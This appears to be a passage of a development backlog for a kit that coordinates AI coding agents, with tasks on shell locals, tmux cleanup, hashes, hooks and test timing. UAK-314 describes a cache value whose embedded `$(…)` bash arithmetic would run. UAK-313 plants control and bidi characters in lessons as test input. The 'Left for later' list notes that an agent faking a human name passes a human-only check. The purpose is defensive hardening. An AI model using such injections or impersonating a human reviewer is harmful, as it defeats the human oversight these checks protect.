- **Acceptance:** `next --json` (the flag after the command) is refused as an unknown flag; only `--json next` works (review of UAK-243). After: for the commands of an allow-list written in the block (`next`, `status` and the others `json_run` answers that have no `--json` of their own, named in the hand-in), a `--json` after the command is read as `uak --json CMD …`. `metrics --json`, `stats --json` and every command with its own `--json` are unchanged, the block sits right before the line `if [ "${1:-}" = --json ]` and is a plain `if` of at most 5 lines; kit/.uak/bin/uak stays within the 330 lines test_v511.py holds, counted with the blocks of UAK-274, UAK-276 and UAK-278 (the hand-in shows the count)
- **Tests:** next_json_after_the_command_is_json, metrics_keeps_its_own_json
- **Verify:** `python3 kit/.uak/tests/test_json_flag_after.py && python3 kit/.uak/tests/test_v511.py`
- **Next step:** the `--json` line of kit/.uak/bin/uak

## UAK-303 · A held-back prompt shows the four characters only where the harness keeps them out of the transcript

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-283
- **Paths:** kit/.uak/bin/guard#check_prompt, kit/.uak/tests/test_prompt_block_words.py, kit/.uak/tests/timings/test_prompt_block_words.txt
- **Reads:** kit/.uak/tests/test_prompt_secret_table.py
- **Test-First:** yes
- **Acceptance:** UAK-251 names the kind, the place and the first 4 characters of what the prompt scan holds back; whether the harness writes a hook's words into its transcript was not checked (review of UAK-251). After: the hand-in cites the hooks page of Claude Code's documentation (code.claude.com/docs/en/hooks) on what a `UserPromptSubmit` block shows to the person and what reaches the model's context or the transcript. If the page says the words reach either, or does not say, the block shows the kind and the place only; if it says they reach neither, the four characters stay, the black box line keeps the kind only, as today; what is held back and what passes is UAK-283's table, unchanged
- **Tests:** the_block_words_follow_the_documented_rule
- **Verify:** `python3 kit/.uak/tests/test_prompt_block_words.py && python3 kit/.uak/tests/test_prompt_secret_table.py`
- **Next step:** the message of `check_prompt` in kit/.uak/bin/guard (after UAK-283)

## UAK-304 · The "Not offered ahead" line of `uak next` has a bound

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-258, UAK-289
- **Paths:** kit/.uak/bin/uak-coordination#coord_next, kit/.uak/tests/test_next_not_offered_cap.py, kit/.uak/tests/timings/test_next_not_offered_cap.txt
- **Reads:** kit/.uak/tests/test_claim_ahead_next.py
- **Test-First:** yes
- **Acceptance:** "Not offered ahead: …" lists every task with an invalid Priority, with no bound (review of UAK-243). After: it names at most 5 and says how many more (`… and N more`); with 5 or fewer it prints as today
- **Tests:** not_offered_ahead_names_five_and_counts_the_rest
- **Verify:** `python3 kit/.uak/tests/test_next_not_offered_cap.py && python3 kit/.uak/tests/test_claim_ahead_next.py`
- **Next step:** the `Not offered ahead` line of `coord_next` in kit/.uak/bin/uak-coordination

## UAK-305 · The kit's own commits pass through the `commit-msg` hook

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-247
- **Paths:** .githooks/commit-msg, kit/.uak/tests/test_root_hook_shims.py, kit/.uak/tests/timings/test_root_hook_shims.txt
- **Reads:** .githooks/pre-push, .githooks/pre-commit, kit/.githooks/commit-msg
- **Test-First:** yes
- **Acceptance:** this repository's `.githooks` has shims for pre-commit and pre-push that run the kit's hooks, and none for `commit-msg`, so UAK-247's hook does not run on commits made here (read 2026-12-04). After: `.githooks/commit-msg` runs `kit/.githooks/commit-msg` with its argument, as pre-push does; a commit in this repository with an AI line is refused, the test fails when a hook of `kit/.githooks` has no shim of the same name in `.githooks`
- **Tests:** every_kit_hook_has_a_root_shim, a_commit_here_with_an_ai_line_is_refused
- **Verify:** `python3 kit/.uak/tests/test_root_hook_shims.py`
- **Next step:** the two shims of .githooks

## UAK-306 · Every `local` of done.sh and review-merge.sh has a first value

- **Type:** bug
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** UAK-257, UAK-260, UAK-261, UAK-274, UAK-276, UAK-277, UAK-279, UAK-281, UAK-287, UAK-288, UAK-289, UAK-294
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_locals_done_merge.py, kit/.uak/tests/timings/test_locals_done_merge.txt
- **Reads:** kit/.uak/tests/test_memory_unset.py
- **Test-First:** yes
- **Acceptance:** `mem_for_task` read an unset local ("out: unbound variable" in the next command, UAK-253), and its reviewer named places to look at, none confirmed, two of them here: `rm_train_ci` (review-merge.sh) and `ahead_commits_note` (done.sh) (2026-12-03). After: in both files every name a `local` declares has a value there (`local a= b=`; an array `=()`), unless it is in the test's allow-list with a reason (a name whose unset state is read on purpose, such as `IFS`, which `=` would empty), the test counts the names declared with no value in the two files and fails above zero outside the allow-list; it runs `rm_train_ci` and `ahead_commits_note` under `set -u` on their empty-input path; the hand-in says, for each of the two, whether it failed before, no behaviour changes: the cases of every existing test of the two files pass unchanged
- **Tests:** done_and_merge_locals_have_values, the_two_named_places_survive_set_u
- **Verify:** `python3 kit/.uak/tests/test_locals_done_merge.py`
- **Next step:** `grep -nE '^[[:space:]]*local ' kit/.uak/bin/lib/done.sh kit/.uak/bin/lib/review-merge.sh`

## UAK-307 · Every `local` of status, claim, messages and the coordination has a first value

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-258, UAK-275, UAK-279, UAK-289, UAK-290, UAK-294, UAK-304
- **Paths:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/messages.sh, kit/.uak/bin/uak-coordination, kit/.uak/tests/test_locals_status_coord.py, kit/.uak/tests/timings/test_locals_status_coord.txt
- **Reads:** kit/.uak/tests/test_memory_unset.py
- **Test-First:** yes
- **Acceptance:** of the places the reviewer of UAK-253 named, `msg_inbox_run` (messages.sh) and `coord_participant` (uak-coordination) are here, not confirmed. After: in the four files every name a `local` declares has a value there, with the allow-list and the rule of UAK-306, the test counts them (zero outside the allow-list) and runs the two functions under `set -u` on their empty-input path; the hand-in says whether each failed before, no behaviour changes: the cases of every existing test of the four files pass unchanged
- **Tests:** status_and_coordination_locals_have_values, inbox_and_participant_survive_set_u
- **Verify:** `python3 kit/.uak/tests/test_locals_status_coord.py`
- **Next step:** `grep -nE '^[[:space:]]*local '` over the four files

## UAK-308 · Every `local` of the other libraries has a first value, and the lint keeps it so

- **Type:** bug
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** UAK-241, UAK-252, UAK-256, UAK-258, UAK-268, UAK-271, UAK-275, UAK-276, UAK-278, UAK-293, UAK-297, UAK-299, UAK-300, UAK-306, UAK-307
- **Paths:** kit/.uak/bin/lib/argv.sh, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/cache.sh, kit/.uak/bin/lib/config.sh, kit/.uak/bin/lib/core.sh, kit/.uak/bin/lib/github.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/json.sh, kit/.uak/bin/lib/ledger.sh, kit/.uak/bin/lib/lint.sh, kit/.uak/bin/lib/lock.sh, kit/.uak/bin/lib/memory.sh, kit/.uak/bin/lib/net.sh, kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/security.sh, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/bin/lib/tests.sh, kit/.uak/bin/lib/tx.sh, kit/.uak/bin/lib/wait.sh, scripts/kit_lint.py#new:check_bare_local,#new:BARE_LOCAL_ALLOWED,#main, kit/.uak/tests/test_locals_other_libs.py, kit/.uak/tests/timings/test_locals_other_libs.txt
- **Reads:** kit/.uak/tests/test_memory_unset.py, kit/.uak/tests/test_locals_done_merge.py
- **Test-First:** yes
- **Acceptance:** `state_load` of core.sh is the last place the reviewer of UAK-253 named. After: in every other library every name a `local` declares has a value there, with the rule of UAK-306; the test counts them and runs `state_load` under `set -u` on an empty claims folder, a check of `scripts/kit_lint.py` fails on a `local` that names a variable with no `=` in any file of `kit/.uak/bin/lib/*.sh` and in the coordination file it reads (read: kit/.uak/bin/uak-coordination, done by UAK-307), naming file and line, unless the name is in `BARE_LOCAL_ALLOWED` with a reason: an allow-list. It passes on the tree after this task and fails on a copy with one bare `local`, no behaviour changes: the cases of every existing test of these libraries pass unchanged, one task for nineteen files on purpose: each changes only its `local` lines, by one mechanical rule, most by fewer than ten names (about 250 in all, counted 2026-12-04), and the lint can land only when every library passes it
- **Tests:** other_library_locals_have_values, state_load_survives_set_u, the_lint_refuses_a_bare_local
- **Verify:** `python3 kit/.uak/tests/test_locals_other_libs.py && python3 kit/.uak/tests/test_memory_unset.py`
- **Next step:** `grep -nE '^[[:space:]]*local '` over the libraries; `main` of scripts/kit_lint.py after UAK-293

## UAK-309 · One test sources every library under `set -u`

- **Type:** test
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-306, UAK-307, UAK-308
- **Paths:** kit/.uak/tests/test_libraries_set_u.py, kit/.uak/tests/timings/test_libraries_set_u.txt
- **Reads:** kit/.uak/bin/uak, kit/.uak/tests/test_hack.py
- **Test-First:** no (no behaviour changes after UAK-306 to UAK-308; the hand-in shows the case red on a copy where `mem_for_task` reads an unset local, UAK-253's case)
- **Acceptance:** the libraries are sourced one by one by tests of their own, and none under `set -u` (2026-12-04). After: one test sources every library of `kit/.uak/bin/lib/*.sh` and the coordination file (read: kit/.uak/bin/uak-coordination) in the order kit/.uak/bin/uak sources them, under `bash -u`, in a fixture with an empty claims folder and a backlog of one task with no Paths, and calls each function that takes no network and no lock on its empty-input path. The list of functions it does not call is written in the test, each with why, it runs (not skipped) on the Linux, macOS (bash 3.2) and Windows jobs, no file outside kit/.uak/tests changes
- **Tests:** every_library_survives_set_u
- **Verify:** `python3 kit/.uak/tests/test_libraries_set_u.py`
- **Next step:** the `for uak_lib in …` line of kit/.uak/bin/uak

## UAK-310 · PROTOCOL.md, AGENTS.md and WHY.md say what v7.0 does

- **Type:** docs
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-247, UAK-248, UAK-249, UAK-257, UAK-260, UAK-273, UAK-274, UAK-276, UAK-278, UAK-281, UAK-287, UAK-288, UAK-289, UAK-290
- **Paths:** kit/.uak/docs/PROTOCOL.md, kit/AGENTS.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_integrate_outside_truth.py, kit/.uak/tests/test_docs_v70_rules.py, kit/.uak/tests/timings/test_docs_v70_rules.txt
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/lint.sh, kit/.uak/tests/test_integrate_truthful.py
- **Test-First:** yes
- **Acceptance:** after UAK-287 the bullets of PROTOCOL.md on work merged outside the gate still say that a human who records a proved merge is its reviewer (`Reviewer: human:NAME`, "vouching for it as its reviewer"); kit/AGENTS.md §3 rule 8 says "A PR merged by a human while its owner is away: any agent runs `uak integrate ID`" with no condition; WHY.md says "anyone may record it" (review of UAK-260, 2026-12-03). After: PROTOCOL.md says what UAK-287 records on every path, that UAK-288 reviews it after the merge (by whom, what an approve and a reject leave), how UAK-289 offers and asks for it, and where UAK-290 counts it; AGENTS.md rule 8 and the `uak integrate` row of WHY.md say the condition in the same words, AGENTS.md rule 4 of the kit's repository wants a WHY.md row for each new rule: rows for the AI lines refused (UAK-246 to UAK-249), `extend` and `Extend-Max` (UAK-278), `land` (UAK-276), `merge --wait` (UAK-274), the docs tier (UAK-273), `UI-Widths` (UAK-257) and the review after the merge (UAK-287, UAK-288), each with its incident and date, kit/AGENTS.md stays within its budget (`uak lint`: 100 lines, 1300 words): the hand-in shows the counts before and after, the test reads PROTOCOL.md and the engine together: each sentence on who records what is checked against a run of `integrate`, as UAK-260's test does; existing lines of `protocol_matches_the_engine_for_review_without_approval` (the text it looks for in PROTOCOL.md) change, with the diff, and a human allows them, no file under kit/.uak/bin changes
- **Tests:** protocol_says_what_integrate_records, agents_rule_says_the_condition, why_has_a_row_per_v70_rule
- **Verify:** `python3 kit/.uak/tests/test_docs_v70_rules.py && python3 kit/.uak/tests/test_integrate_outside_truth.py`
- **Next step:** the section "Merged outside uak" of kit/.uak/docs/PROTOCOL.md (as UAK-260 left it); rule 8 of §3 in kit/AGENTS.md; the `uak integrate` row of kit/.uak/docs/WHY.md

## Left for later

- Whether tasks that touch the engine may ride the merge train with one human, and the owner's exclusive window after an approval: decisions about the gate, the human's.
- A squash option for `uak merge` and for `land`: a decision about how the gate merges (v70-stability.md and v70-flow.md, Left for later).
- An agent that invents a human name never seen on claims still passes `integrate_human_only` where no guard runs: nothing on claims tells it from a person. Closing it needs a signed identity, new work.
- Records written before UAK-287 that say `Reviewer: human:NAME` for work nobody reviewed cannot be told from real reviews; they are not counted by UAK-290. A human may list them by date.
- The dashboard's card for the work merged without a review, and its offer to reviewers: page work that goes through the design chain; the digest, doctor, metrics and `uak next` reach people first (UAK-289, UAK-290).
- The setup page in Spanish shows the findings of `doctor` in English (H7): translating the engine's findings is page and wording work for the design chain and a translator.
- If UAK-281 waits for v7.1, the human cancels it or narrows its Paths, so UAK-310, which waits for it on PROTOCOL.md, can land in v7.0.
- `claim_way_out` and the amend: UAK-285 holds the case of a narrowed holder; nothing more was asked.
## UAK-311 · A pull request never carries `known-files.txt`: the gate writes it into every merge

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-261, UAK-272
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_prepare_candidate,#rm_train_build,#rm_regenerate,#merge_run_gate,#new:rm_regen_declared, scripts/kit_hashes.py#shipped,#main, .github/workflows/test.yml, AGENTS.md, CONTRIBUTING.md, kit/.uak/docs/WHY.md#new:row:known-files.txt, kit/.uak/tests/test_generated_every_merge.py, kit/.uak/tests/timings/test_generated_every_merge.txt
- **Reads:** kit/.uak/bin/lib/config.sh, kit/.uak/tests/test_generated_conflict.py, kit/.uak/tests/test_gate_scope.py, kit/.uak/tests/test_install_light.py, kit/.uak/tests/test_tutorial_video.py, install.sh, kit/.uak/bin/skill, scripts/ci_select.py
- **Test-First:** yes
- **Acceptance:** what was seen (read 2026-12-04): all 18 open pull requests change `kit/.uak/settings/known-files.txt` (4 to 13 added lines each); `feat/uak-258` holds two commits "Merge main into feat/uak-258: known-files.txt regenerated (the only conflict)", `feat/uak-260` holds eight "known-files" commits. Each merge to main adds lines in the same sorted list, so the other pull requests conflict on GitHub, and GitHub runs no `pull_request` workflow for a pull request with a conflict: the author merges main by hand, regenerates, pushes, and waits a new CI round (one pull request was resolved three times). The gate already regenerates the file when it is the only conflict (UAK-203), but only inside its own clone: the forge still shows the conflict and the pull request's CI does not run, the fix chosen, and why: pull requests stop carrying the file; the gate regenerates it on every merge commit it makes. Rejected, and not written: an attributes line `merge=union` (the readers would accept it: install.sh and `skill` test one hash per line with `grep -qx`, the tests read it as a set; but GitHub's mergeability does not use the union driver (GitHub community discussion 9288, not contradicted by GitHub's documentation), so the forge would still show the conflict, and the union's unsorted lines would fail `kit_hashes.py --check` and the gate's own check of the file). Rejected: a commit by CI on main after each merge (main is protected; the merge train's candidates are checked before they reach main, so they need the file already), after: whenever the base tip's PROJECT.md declares `Generated: PATH = COMMAND`, the gate runs COMMAND on the merge commit (the regeneration of UAK-203, `rm_regenerate`, now also without a conflict) and the file in the commit that lands is COMMAND's output, whether the branch changed the file, left it as on its merge base, or changed it by hand. This happens before smoke and Verify, in the single merge (`rm_prepare_candidate`) and for each tip of the train (`rm_train_build`), so the tests the gate runs read the file that lands. The record says `Regenerated: PATH` only when the output differs from the merge's own file; the NOTE "the forge may still show the pull request as conflicting" is printed only when there was a conflict, and every sentence the gate prints about the file is tested in its state (no change, changed without conflict, changed after a conflict, COMMAND failed, over `Generated-Seconds`), `scripts/kit_hashes.py` reads the history once (one `git log` over `kit/` with the raw changes of every commit against each parent, plus the root commits' trees), not one `git ls-tree` per commit: the output is byte for byte the old one on this repository's history (the hand-in shows both files' hashes and both times; today `--check` takes 55 s on a Jetson for 2,232 commits) and on the test's fixture history with a merge, a rename, a mode change, a deleted file and a skipped path, CI: on a `pull_request` event and on `workflow_dispatch`, the jobs run `python3 scripts/kit_hashes.py` (write) before the tests instead of `--check`, so a pull request's tests read the list of its merge result; on a push to main and to `uak-train/**` they keep `--check`. The step's name says which. Its first line on main, when the list is stale (a forge merge outside the gate), names the merge to blame and the command (`python3 scripts/kit_hashes.py`, then commit on main); the wording of UAK-272 for the rest stays, AGENTS.md (the repository's, line 10) and CONTRIBUTING.md say: never commit `known-files.txt` in a pull request, the gate writes it; a branch that has it changed puts back main's copy with `git checkout origin/main -- kit/.uak/settings/known-files.txt`. The test pastes that command into a branch that changed the file and reads the branch's diff: the file is no longer in it. WHY.md gains the row `known-files.txt` with this evidence, what must not change: a conflict in a generated file is still resolved as UAK-203 does (the cases of test_generated_conflict.py and test_gate_scope.py pass unchanged); a COMMAND that changes another file, leaves an untracked one, moves HEAD or deletes the file is refused as today, by the same sentences; a project with no `Generated:` line starts no new process at merge (the test counts them); the key and COMMAND are read from the base only, Left out, said in the hand-in: a merge done on the forge outside the gate (`land`, the GitHub button) leaves main's list stale until someone runs the command on main; CI on main says so in its first line
- **Tests:** a_branch_without_the_file_lands_it_regenerated, a_hand_edited_list_lands_as_the_command_writes_it, the_train_regenerates_each_tip, smoke_reads_the_regenerated_list, no_generated_line_starts_nothing, the_conflict_note_only_after_a_conflict, one_history_read_gives_the_same_list, the_pasted_checkout_drops_the_file_from_the_branch
- **Verify:** `python3 kit/.uak/tests/test_generated_every_merge.py && python3 kit/.uak/tests/test_generated_conflict.py`
- **Next step:** the line `rm_gate_env; rm_regenerate || return 1` in `rm_cand_merge` (read it, do not edit: UAK-261 holds it) and where `rm_prepare_candidate` calls `rm_gate_env`; `shipped` in scripts/kit_hashes.py

## UAK-312 · `uak up` closes the windows of finished tasks it opened, and says how many are alive

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** none
- **Paths:** kit/.uak/bin/up, kit/.uak/docs/CLI.md#row:up, kit/.uak/tests/test_up_tmux_tidy.py, kit/.uak/tests/timings/test_up_tmux_tidy.txt
- **Reads:** kit/.uak/bin/wt, kit/.uak/bin/lib/commands.tsv, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/json.sh
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-04, a teammate's machine): 27 agent sessions alive since 27 October, about 3 GB of memory. `up --tmux` (kit/.uak/bin/up) opens one tmux window per task, named by the task's ID, in the session `uak-<repo>`, and nothing ever closes one (read on main 2026-12-04), after: every window `up` opens is marked with tmux user options (`@uak-task ID` on the window; `@uak-up` on a session `up` created), and its window id is used, never its name, to find it again. `uak up --tidy` (also with no N) reads the board once (one status read, not one per window) and closes each marked window of the session whose task is INTEGRATED or CANCELLED; a window of a task in AVAILABLE, CLAIMED, BLOCKED or REVIEW is kept. It prints one line per window closed (`UP: closed ID (INTEGRATED)`) and one summary (`UP: N windows alive: X working, Y in review, Z released`). Every `up N --tmux` does the same before it opens new windows, never closes what it did not open: a window without the marker (opened by an older kit, or by a person) and any other session are not touched. Windows of `uak-<repo>` without the marker whose name is the ID of a finished task are counted and named, with the one command a person runs to close each (`tmux kill-window -t ID-of-the-window`, by id); the test pastes that command into its tmux and reads the window list after, `up` without `--tmux` and with marked windows alive prints the summary line and `uak up --tidy` as the command that closes the finished ones; with none alive it prints what it prints today. With no tmux on the machine (Windows' Git Bash), `--tidy` says tmux is not here and exits 0, every sentence above is tested in its state (nothing alive, only finished, mixed, unmarked finished, no tmux, a session that is not `up`'s), with a stand-in `tmux` on PATH (set from inside bash) that records every call: the test reads the whole record and fails on any `kill-window` of a window that is not marked and finished, and on any `kill-session`. One more case runs a real tmux where it is installed and prints a counted SKIP where it is not, what must not change: `up N` still claims through `wt new` and opens the same windows with the same commands; the cap of `Max-Worktree-Agents`; the registry's usage line (kit/.uak/bin/lib/commands.tsv, held whole by UAK-294) and the generated row of CLI.md's command index are not changed here, only the prose row of `up` (the registry gains `--tidy` with UAK-294 or later)
- **Tests:** tidy_closes_only_finished_marked_windows, a_window_in_review_is_kept, an_unmarked_window_is_named_not_closed, the_pasted_kill_command_closes_that_window, up_says_how_many_are_alive, tidy_without_tmux_says_so, no_session_is_ever_killed
- **Verify:** `python3 kit/.uak/tests/test_up_tmux_tidy.py`
- **Next step:** the `if [ "$tmux" = yes ]` block at the end of kit/.uak/bin/up; `uak --json status` for the states (CLI.md, "Result codes and `--json`")

## UAK-313 · One cleaner for every text the kit shows from an untrusted source, and the lint asks for it

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** none
- **Paths:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/untrusted.py, kit/.uak/bin/lib/memory.sh#mem_select,#mem_similar, scripts/kit_lint.py#PORTABILITY,#check_portability,#new:CLEAN_COPIES, kit/.uak/tests/test_untrusted_clean.py, kit/.uak/tests/timings/test_untrusted_clean.txt
- **Reads:** kit/.uak/bin/lib/core.sh, kit/.uak/tests/test_lesson_read_cap.py, kit/.uak/tests/test_lessons_loop.py
- **Test-First:** yes
- **Acceptance:** what was seen (reviews of UAK-300, UAK-276, UAK-247 and UAK-264, 2026-12-03 and 04): the kit has three hand-written copies of one byte-level cleaner, `clean()` inside `mem_select` (memory.sh, on main), `land_clean` (UAK-276's branch) and `clean()` of trailers.sh (UAK-247's branch), plus the identity's own rule (core.sh). They disagree: the lessons' copy lets bidi controls and U+2028 through, and `mem_similar` has a filter of its own that no test pins under `LC_ALL=C`. The callers that print lessons raw are UAK-320's, after: kit/.uak/bin/lib/untrusted.sh holds the one shell cleaner: `UAK_CLEAN_AWK`, the awk functions as text that an awk caller puts before its own program, and `uak_clean MAX` that filters stdin to stdout with it; kit/.uak/bin/lib/untrusted.py holds `clean(text, max_chars)` for Python. Both read bytes and keep only an allow-list: printable ASCII; a valid UTF-8 character that is not a control (C0, DEL, C1 U+0080 to U+009F), not invisible (U+200B to U+200F, U+2060, U+FEFF), not a bidi control (U+202A to U+202E, U+2066 to U+2069) and not U+2028 or U+2029. A tab is a space; every other character, and every byte that starts no valid UTF-8 character (a lone continuation, a lead cut short, an overlong lead, a surrogate, above U+10FFFF), is `?`. MAX counts characters, a cut never falls inside one, and a cut text ends with `…` and says how many characters were left out (the lessons' "(cut: N more)" wording stays), untrusted.sh is sourced by the files that use it (memory.sh here), never added to the dispatcher's list of libraries (kit/.uak/bin/uak keeps its 330-line cap), one table of bytes in the test (every class above, at the start, middle and end, at MAX and MAX+1) is run through both cleaners and both give the same output, under `LC_ALL=C` and under a UTF-8 locale, on Linux, macOS and Windows, `mem_select` and `mem_similar` use `UAK_CLEAN_AWK`; their own copies go. A lesson planted by hand with ESC, BEL, a bidi control, U+2028 and invalid bytes shows `?` in their place in what the next command and the recall command print (read through the kit's own command, as a person runs it), and the test reads the whole output of each, scripts/kit_lint.py gains the rule `clean-copy` in PORTABILITY: a shell line that decodes UTF-8 by hand or tests the C1 range (`index(BYTES,` or the bounds 128 and 159 on one line, or `\200-\237`) outside untrusted.sh is a finding that names `uak_clean`; `CLEAN_COPIES` lists each copy left for a later move, by file and function, with its reason (`land_run`, UAK-276; trailers.sh `clean`, UAK-247; core.sh `identity`, held by UAK-275 and UAK-299), and a copy not in the list fails. The test runs the lint on a copy of the tree with one new copy added and reads the finding, one task, not two, on purpose: a cleaner with no caller proves nothing, and the lint rule has nothing to point to without it; `mem_select` is the caller whose copy the shared one replaces, what must not change: the cases of test_lesson_read_cap.py and test_lessons_loop.py pass unchanged; plain ASCII lessons print byte for byte as today; no new process per lesson (the cleaner runs inside the reader's own awk)
- **Tests:** both_cleaners_agree_on_the_byte_table, a_cut_never_splits_a_character, a_planted_lesson_reaches_no_terminal_raw, mem_similar_filters_under_lc_all_c, the_lint_finds_a_new_copy, the_listed_copies_pass_the_lint
- **Verify:** `python3 kit/.uak/tests/test_untrusted_clean.py && python3 kit/.uak/tests/test_lesson_read_cap.py && python3 scripts/kit_lint.py`
- **Next step:** `clean()` and `u8()` inside the awk of `mem_select` (kit/.uak/bin/lib/memory.sh): they become `UAK_CLEAN_AWK`; the rule `config-reader-copy` in scripts/kit_lint.py is the model of the new one

## UAK-314 · The first `uak next` of the day never waits on a silent server, and a bad cache cannot break it

- **Type:** bug
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** none
- **Paths:** kit/.uak/bin/lib/status.sh#machine_notes,#new:kit_latest_ask, kit/.uak/docs/CLI.md#row:next, kit/.uak/tests/test_next_kit_check_bounded.py, kit/.uak/tests/timings/test_next_kit_check_bounded.txt
- **Reads:** kit/.uak/bin/uak-coordination, kit/.uak/bin/lib/net.sh, kit/.uak/bin/lib/json.sh, kit/.uak/tests/test_next_machine_notes.py
- **Test-First:** yes
- **Acceptance:** what was seen (review of UAK-258, 2026-12-04; read on main at c42ed43b1, where UAK-258 is merged): once a day `machine_notes kit` asks for the kit's tags with `git ls-remote` inside `uak next`, bounded only by a low-speed limit, so a server that accepts the connection and stays silent made the first `next` wait 31 s. The cache `uak-kit-latest` is read with a loose pattern (`[0-9]*.[0-9]*.[0-9]*`) and its parts go into `$((10#…))`: a corrupt value prints a bash error and cuts the rest of `next`, and a value such as `1.2.a[$(…)]` is run by the arithmetic (it needs write access to `.git`). A directory or an unwritable file at that path prints a shell error on every `next` (the redirect fails before its `2>/dev/null`) and asks the network every time; the cache is written in place. A Verify of `none` or `manual` is named as a missing tool. The update line says `--update .`, which is the worktree when `next` runs in one. The JSON keys `missing_tools`, `kit_here`, `kit_newest` and `kit_command` are in no document, after: `next` never waits on the network for this note. When the cache is older than a day, `next` starts the ask in the background (detached, stopped after 20 s by its own timer, no `timeout` needed) and prints what the cache already says; the answer is written to a temp file and renamed over the cache, and shows from the next `next` on. The time of the ask is written first, so ten agents that run `next` at once start one ask, not ten (no `mkdir` lock: UAK-293's lint keeps them out). The hand-in times `next` against a stand-in server that accepts and never answers: under 2 s more than with no network, on each system, the cache is read with the same strict check as the network's answer (three numbers of digits only, each at most 6 digits); anything else is ignored and asked again, with no error printed and the rest of `next` printed whole. A directory at that path, or a file that cannot be written: one line once a day that says the path and that the check is off until it can be written, never a shell error, the words `none`, `manual`, `n/a` and `-` as the whole Verify are not tools. The update line names the main checkout (the root of the common Git directory), quoted as today, and the test pastes it and reads where install.sh ran, CLI.md's `next` rows say the note, when it is asked, and the four JSON keys with their meaning, what must not change: the lines of `next` when the cache is fresh, the "Missing here" line for a real tool, `UAK_KIT_PIN` turning the note off, and the cases of test_next_machine_notes.py pass unchanged
- **Tests:** a_silent_server_does_not_slow_next, ten_nexts_start_one_ask, a_corrupt_cache_is_ignored_quietly, arithmetic_in_the_cache_is_never_run, an_unwritable_cache_says_so_once, verify_none_names_no_tool, the_pasted_update_line_runs_on_the_main_checkout
- **Verify:** `python3 kit/.uak/tests/test_next_kit_check_bounded.py && python3 kit/.uak/tests/test_next_machine_notes.py`
- **Next step:** the `kit)` branch of `machine_notes` in kit/.uak/bin/lib/status.sh (the `ls-remote` line and the `printf … > "$cdir/uak-kit-latest"`)

## UAK-315 · Two slow test files fit under the 300 s bound of a re-run again

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-291
- **Paths:** kit/.uak/tests/test_agents_lock_race.py#twelve_launches_keep_the_cap,#main, kit/.uak/tests/timings/test_agents_lock_race.txt, kit/.uak/tests/test_merge_wait.py, kit/.uak/tests/timings/test_merge_wait.txt
- **Reads:** scripts/ci_select.py, scripts/ci_timings.py, scripts/kit_lint.py
- **Test-First:** no (the cases exist and pass; the task makes them cheaper on the slow systems and proves it with a CI run)
- **Acceptance:** what was seen (2026-12-03 and 04): test_agents_lock_race.py took 462 s on Windows (its timing line says `windows 515`) and `twelve_launches_keep_the_cap` reached 76 of the 80 looks there; test_merge_wait.py says `ci 323` (macOS 258.2 s on run 47259086670). A file over 300 s is not run again when it fails (scripts/ci_select.py, "not run again: … takes N s"), so one slow runner fails the job with no second try, after: each file's measured time is under 240 s on every system of a CI run, so its timing line (max × 1.25) is under 300 s: by fewer rounds on the slow system with the reason in the case's note (as `twelve_launches_without_an_exclusive_mkdir` does on Windows), or a cheaper set-up, never by deleting a case or an assertion; a case that does not run on a system prints a counted SKIP with its reason. The hand-in names the CI run measured and `scripts/ci_timings.py --run N` agrees with both timing files, `twelve_launches_keep_the_cap` says in its note the most looks seen and fails at the bound as today; on Windows it keeps at least 8 rounds, what must not change: every case of both files still runs on Linux; the assertions are the same lines; `lock_function` of the lock test is UAK-291's, and the measure is taken after UAK-291 lands, because its cases then go through lib/lock.sh
- **Tests:** twelve_launches_keep_the_cap, twelve_launches_without_an_exclusive_mkdir, merge_wait_lands_when_the_forge_turns_green, merge_wait_stops_at_the_train_bound, a_stale_candidate_ends_as_the_next_merge_does
- **Verify:** `python3 kit/.uak/tests/test_agents_lock_race.py && python3 kit/.uak/tests/test_merge_wait.py && python3 scripts/kit_lint.py`
- **Next step:** `rounds = 20` in `twelve_launches_keep_the_cap`; `WINDOWS_SET` and `CASES` of test_merge_wait.py

## UAK-316 · UAK-260's truth table runs under the re-run bound on macOS and Windows

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-260, UAK-287
- **Paths:** kit/.uak/tests/test_integrate_outside_truth.py, kit/.uak/tests/timings/test_integrate_outside_truth.txt, kit/.uak/tests/test_integrate_outside_rows.py, kit/.uak/tests/timings/test_integrate_outside_rows.txt
- **Reads:** scripts/ci_select.py, scripts/ci_timings.py, kit/.uak/bin/lib/done.sh
- **Test-First:** no (the cases exist on UAK-260's branch; the task moves them and measures them)
